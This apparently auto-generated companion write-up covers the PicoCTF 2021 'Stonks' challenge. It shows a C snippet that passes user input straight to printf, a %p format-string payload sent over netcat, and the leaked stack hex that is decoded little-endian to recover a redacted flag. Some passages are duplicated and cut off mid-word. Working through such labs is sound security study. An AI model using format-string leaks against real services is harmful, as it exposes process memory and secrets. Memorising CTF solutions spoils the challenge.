# Stonks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F0F04EEFB3F393D4`
> Repository: vivian-dai/PicoCTF2021-Writeup
> Original path: Binary Exploitation/Stonks/README.md
> Source: https://github.com/vivian-dai/PicoCTF2021-Writeup/blob/628e5eb69d504234fcb1581cb4c7d3d8c09b4fb8/Binary%20Exploitation/Stonks/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

I decided to try something noone else has before. I made a bot to automatically trade stonks for me using AI and machine learning. I wouldn't believe you if you told me it's unsecure! vuln.c nc mercury.picoctf.net 53437

## Concept

I decided to try something noone else has before. I made a bot to automatically trade stonks for me using AI and machine learning. I wouldn't believe you if you told me it's unsecure! vuln.c nc mercury.picoctf.net 53437

## Objective

Reproduce the documented solution for Stonks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Approach
- Approach (command 2)

## Tools

netcat

## Phases

### analysis: Approach

Connect to the shell with nc mercury.picoctf.net 53437 Take a look at and notice the printf(user_buff); (I was kinda directed to this so I'm not entirely sure why it's this specifically that's important). This part: looks like hex. I reformatted it in notepad (and also took out everything before (nil) which I guess was padding or something): and jammed it into HxD which gives: it looks like <REDACTED_FLAG> is the flag except each 4 character block is reversed (little end

```c
char *user_buf = malloc(300 + 1);
printf("What is your API token?\n");
scanf("%300s", user_buf);
printf("Buying stonks with token:\n");
printf(user_buf);
```

**Expected:** 0x8b953900x804b0000x80489c30xf7fa5d800xffffffff0x10x8b931600xf7fb31100xf7fa5dc7(nil)0x8b941800x20x8b953700x8b953900x6f6369700x7b4654430x306c5f490x345f74350x6d5f6c6c0x306d5f790x5f79336e0x346364620x616535320xffbd007d
...
8b9418028b953708b953906f6369707b465443306c5f49345f74356d5f6c6c306d5f795f79336e3463646261653532ffbd007d
...
‹”‹•7¹S<REDACTED_FLAG>

### analysis: Approach (command 2)

Connect to the shell with nc mercury.picoctf.net 53437 Take a look at and notice the printf(user_buff); (I was kinda directed to this so I'm not entirely sure why it's this specifically that's important). This part: looks like hex. I reformatted it in notepad (and also took out everything before (nil) which I guess was padding or something): and jammed it into HxD which gives: it looks like <REDACTED_FLAG> is the flag except each 4 character block is reversed (little end

```bash
What would you like to do?
1) Buy some stonks!
2) View my portfolio
1
Using patented AI algorithms to buy stonks
Stonks chosen
What is your API token?
%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p%p
Buying stonks with token:
<REDACTED_SECRET>
Portfolio as of Thu Apr  8 01:52:11 UTC 2021

2 shares of H
5 shares of AF
34 shares of O
25 shares of SOF
229 shares of YQWO
Goodbye!
```

**Expected:** 0x8b953900x804b0000x80489c30xf7fa5d800xffffffff0x10x8b931600xf7fb31100xf7fa5dc7(nil)0x8b941800x20x8b953700x8b953900x6f6369700x7b4654430x306c5f490x345f74350x6d5f6c6c0x306d5f790x5f79336e0x346364620x616535320xffbd007d
...
8b9418028b953708b953906f6369707b465443306c5f49345f74356d5f6c6c306d5f795f79336e3463646261653532ffbd007d
...
‹”‹•7¹S<REDACTED_FLAG>

## Source

- Repository: `vivian-dai/PicoCTF2021-Writeup`
- Path: `Binary Exploitation/Stonks/README.md`
- Commit: `628e5eb69d504234fcb1581cb4c7d3d8c09b4fb8`
- URL: https://github.com/vivian-dai/PicoCTF2021-Writeup/blob/628e5eb69d504234fcb1581cb4c7d3d8c09b4fb8/Binary%20Exploitation/Stonks/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
